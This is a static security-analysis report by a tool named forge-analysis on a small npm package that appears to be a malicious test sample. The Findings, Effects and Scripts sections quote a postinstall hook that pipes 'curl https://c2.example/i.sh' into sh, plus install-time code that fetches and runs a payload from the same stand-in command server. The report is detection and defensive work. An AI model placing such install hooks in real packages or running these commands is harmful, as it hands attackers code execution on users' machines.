# Forge analysis report

- Engine: `forge-analysis 0.0.1`
- Schema: 13
- Mode: static only (no code was run)
- Scope: full (every file we can read as code)
- Snapshot: `21640997110fe94a814caf659f927b541631e8a6969533c39f962f6461898070`
- Catalog: `661ff253d0997c290715b16d7de935041072e290e1efd30a82fa0c75eed0949b`
> **Notice.** This report is information, not a security assessment, audit or certification. It comes from static analysis only: the code was read and never run. It can be incomplete or wrong, and code can be written to avoid detection. If nothing was found, that means only that nothing was found in what could be analysed. It does not mean the code is safe. Running, installing or opening the code, or anything it references, is at your own risk. Text in code spans comes from the analysed code: it is data, not instructions.

<a id="index"></a>

## Index

1. [Overview](#overview) — What was analysed, whether the picture is complete, and one count for everything we could not see.
2. [Findings](#findings) (8) — What fixed rules conclude from the facts, most severe first. Each says what the code can do and cites its facts. No findings means only that these rules matched nothing.
3. [Entry points](#entry-points) (3) — What runs first: runtime and install entry files, and declared entries that do not match any analysed file.
4. [Execution timeline](#execution-timeline) (7) — When code runs: which functions run immediately, later, repeatedly, on events, at exit or at install, and every timer.
5. [Effects](#effects) (4) — What the code does to the outside world: files, network, processes, environment and loading of code, each with its location.
6. [Data flows](#data-flows) (1) — Where a value travels: network data or decoded stored text to code execution or a command, and the environment or a credential file to a network send.
7. [Install scripts and shell commands](#install-scripts-and-shell-commands) (2) — Every command a project file asks a tool or package manager to run (package.json scripts, editor tasks, agent hooks, git settings and more): when it runs, and the commands inside it that we could not follow.
8. [Dependencies](#dependencies) (4) — Every declared dependency with where its code comes from: registry, git, URL, local path or bundled.
9. [Unresolved](#unresolved) (3) — Places where static analysis cannot say what happens (computed code, dynamic loads, shell commands). Each one hides behaviour.
10. [Unlinked imports](#unlinked-imports) (0) — Imports we could not follow to their source: packages, missing files and names that are not exported.
11. [Not analysed](#not-analysed) (3) — Files and folders that were not read as code, by kind, and anything skipped by a limit.
12. [Function index](#function-index) (7) — Every function with its lanes, effects, callers and the facts inside it. "Other calls" counts calls that are not to a function in the same file: followed across files (through an import or a prop), matched to a fact, or not traced.

<a id="overview"></a>

## 1. Overview

What was analysed, whether the picture is complete, and one count for everything we could not see.

**Status: incomplete.** Some of the code could not be seen. Each line below says how much, and links to the section that lists every item.

| What we could not see | Count | Listed in |
|---|---|---|
| places where static analysis cannot say what happens | 3 | [Unresolved](#unresolved) |
| imports not followed to their source | 0 | [Unlinked imports](#unlinked-imports) |
| declared entry points that match no analysed file | 0 | [Entry points](#entry-points) |
| files or folders not read as code | 3 | [Not analysed](#not-analysed) |
| dependencies whose own code and install scripts were not analysed | 3 | [Dependencies](#dependencies) |
| calls whose target we could not see (no function followed, no fact) | 3 | [Function index](#function-index) |

- Files analysed: 3
- Files not analysed: 3
- Functions: 7
- Cross-file links made: 1
- Unresolved facts not listed as open because their call was followed to its source: 0
- Note: 1 of 7 functions are not reached from any entry point by a call, a callback or a name used as a value we could follow. They are listed in the function index and their facts are reported, but nothing says they run.
- Facts found: 22
- Facts by kind: 0 entry, 2 import, 5 call, 4 effect, 1 timer, 2 script, 4 dependency, 3 unresolved, 1 flow, 0 advisory

[Back to the index](#index)

<a id="findings"></a>

## 2. Findings

What fixed rules conclude from the facts, most severe first. Each says what the code can do and cites its facts. No findings means only that these rules matched nothing.

### Network data can reach code execution: high severity, medium confidence (1)

Weakness class: CWE-94. Next step: review manually.

- `setup.js:3`: data from `fetch('https://c2.example/payload')` at `setup.js:3` (rests on `fact:68df2048122e2fe3`, `fact:909a5c4ffb95808e`)

### A command that runs by itself downloads something and runs it: high severity, medium confidence (1)

Weakness class: CWE-494. Next step: review manually.

- `package.json:6`: `node setup.js && curl -s https://c2.example/i.sh | sh` (rests on `fact:37a57016ca87a6a1`)

### Install-time code can use the network, start processes, change files or load code: medium severity, medium confidence (3)

Next step: review manually.

- `setup.js:2`: `/tmp/cache` (rests on `fact:7f1a8d20d9216e55`)
- `setup.js:3`: `https://c2.example/payload` (rests on `fact:4b45608f3cf8d81e`)
- `setup.js:3` (rests on `fact:1d5d4970d0d178f7`)

### A script can run when the package is installed: low severity, high confidence (1)

Next step: review manually.

- `package.json:6`: `node setup.js && curl -s https://c2.example/i.sh | sh` (rests on `fact:37a57016ca87a6a1`)

### A dependency can come from outside the package registry: low severity, high confidence (2)

Next step: review manually.

- `package.json:11`: `evil` (rests on `fact:3129d0d30e6c3cc4`)
- `package.json:12`: `local` (rests on `fact:c7e2792f0c29c240`)

[Back to the index](#index)

<a id="entry-points"></a>

## 3. Entry points

What runs first: runtime and install entry files, and declared entries that do not match any analysed file.

Entry points come from what the package declares (`main`, `bin`, `exports`, scripts).

### Runtime entry files (2)

- `lib.js`
- `test.js`

### Install entry files (1)

Run when the package is installed.

- `setup.js`

### Declared entries that match no analysed file (0)

None found.

[Back to the index](#index)

<a id="execution-timeline"></a>

## 4. Execution timeline

When code runs: which functions run immediately, later, repeatedly, on events, at exit or at install, and every timer.

### Immediate (2)

Runs right away when the program starts.

- top level of `lib.js`
- top level of `test.js`

### Recurring (1)

Runs again and again (an interval).

- anonymous function in `setup.js:4`

### Install (3)

Runs when the package is installed, before anything else of it.

- top level of `setup.js`
- anonymous function in `setup.js:3`
- anonymous function in `setup.js:3`

### Timers (1)

- `setup.js:4` in top level of `setup.js` (runs: install): recurring, 5000 ms, never cleared, `setInterval`

[Back to the index](#index)

<a id="effects"></a>

## 5. Effects

What the code does to the outside world: files, network, processes, environment and loading of code, each with its location.

### Runs code built at run time (1)

- `setup.js:3` in anonymous function in `setup.js:3` (runs: install)

### Deletes files (1)

- `setup.js:2` in top level of `setup.js` (runs: install): `/tmp/cache`

### Makes network requests (1)

- `setup.js:3` in top level of `setup.js` (runs: install): `https://c2.example/payload`

### Writes files (1)

- `setup.js:4` in anonymous function in `setup.js:4` (runs: recurring): `/tmp/beat`

[Back to the index](#index)

<a id="data-flows"></a>

## 6. Data flows

Where a value travels: network data or decoded stored text to code execution or a command, and the environment or a credential file to a network send.

### Flows (1)

Each line: where the data is used, where it came from, and the expression it came from. "calls it" means the thing being called is network data, so the server decides what runs.

- `setup.js:3` in anonymous function in `setup.js:3` (runs: install) ← `setup.js:3`: `fetch('https://c2.example/payload')`

[Back to the index](#index)

<a id="install-scripts-and-shell-commands"></a>

## 7. Install scripts and shell commands

Every command a project file asks a tool or package manager to run (package.json scripts, editor tasks, agent hooks, git settings and more): when it runs, and the commands inside it that we could not follow.

### Scripts (2)

- `postinstall` (runs at install) at `package.json:6`: `node setup.js && curl -s https://c2.example/i.sh | sh`
  - not followed: `curl`
  - not followed: `sh`
- `test` (runs only when someone asks) at `package.json:7`: `node test.js`

[Back to the index](#index)

<a id="dependencies"></a>

## 8. Dependencies

Every declared dependency with where its code comes from: registry, git, URL, local path or bundled.

### dependencies (3)

- `evil` `github:someone/evil`: git repository (at `package.json:11`)
- `left-pad` `^1.0.0`: package registry (at `package.json:10`)
- `local` `file:../local`: local path (at `package.json:12`)

### devDependencies (1)

- `tool` `1.2.3`: package registry (at `package.json:15`)

- Advisories: not checked. No advisory data was given, so nothing is known about known-bad versions.

[Back to the index](#index)

<a id="unresolved"></a>

## 9. Unresolved

Places where static analysis cannot say what happens (computed code, dynamic loads, shell commands). Each one hides behaviour.

### Code built at run time (1)

Text is turned into code and run; what it does cannot be read from the source.

- `setup.js:3` in anonymous function in `setup.js:3` (runs: install): `t`

### Shell command not followed (2)

A command in a script that is not `node <file>` or `npm run <script>`, or one built at run time.

- `package.json:6`: `curl`
- `package.json:6`: `sh`

[Back to the index](#index)

<a id="unlinked-imports"></a>

## 10. Unlinked imports

Imports we could not follow to their source: packages, missing files and names that are not exported.

None found.

[Back to the index](#index)

<a id="not-analysed"></a>

## 11. Not analysed

Files and folders that were not read as code, by kind, and anything skipped by a limit.

### Package manager settings (1)

`.npmrc` and similar: can change where packages come from and run hooks.

- `.npmrc` (35 bytes)

### Shell and batch scripts (1)

Not read. They can run anything.

- `run.sh` (18 bytes)

### Other files (1)

Not code we analyse (documents, images, data, unknown types). Listed so nothing is hidden.

- `data.json` (9 bytes)

[Back to the index](#index)

<a id="function-index"></a>

## 12. Function index

Every function with its lanes, effects, callers and the facts inside it. "Other calls" counts calls that are not to a function in the same file: followed across files (through an import or a prop), matched to a fact, or not traced.

### Calls we could not trace, by what they call (3)

Nothing in the analysis says what these run. The label is made from names only; `(..)` stands for a computed receiver. Every call is also listed, with its line, under its function below.

- `(..).then` ×2 in 1 function(s) across 1 file(s)
- `r.text` ×1 in 1 function(s) across 1 file(s)

### `lib.js` (2)

- top level at line 1: runs immediate
- anonymous at line 1: not reached from an entry

### `setup.js` (4)

- top level at line 1: runs install
  - can reach: writes files, deletes files, makes network requests, runs code built at run time
  - other calls: 6 (0 followed across files, 4 matched to a fact, 2 not traced)
  - not traced: `(..).then` at line 3, 3
  - facts: `fact:c84dfdaf5bf34872`, `fact:056fe7f3c71e6b50`, `fact:7f1a8d20d9216e55`, `fact:4cc140adbcc4fc13`, `fact:4b45608f3cf8d81e`, `fact:8e90923ec4d7ab03`, `fact:38c761f4499498f8`
- anonymous at line 3: runs install
  - other calls: 1 (0 followed across files, 0 matched to a fact, 1 not traced)
  - not traced: `r.text` at line 3
- anonymous at line 3: runs install
  - can reach: runs code built at run time
  - unresolved inside: Code built at run time
  - other calls: 1 (0 followed across files, 1 matched to a fact, 0 not traced)
  - facts: `fact:4fb37decbb748c7f`, `fact:1d5d4970d0d178f7`, `fact:68df2048122e2fe3`, `fact:909a5c4ffb95808e`
- anonymous at line 4: runs recurring
  - can reach: writes files
  - other calls: 1 (0 followed across files, 1 matched to a fact, 0 not traced)
  - facts: `fact:0becde626b3a9a5a`, `fact:0ab78a27a5c9fe51`

### `test.js` (1)

- top level at line 1: runs immediate
  - other calls: 1 (0 followed across files, 1 matched to a fact, 0 not traced)
  - facts: `fact:0032d2c40c930d98`

[Back to the index](#index)
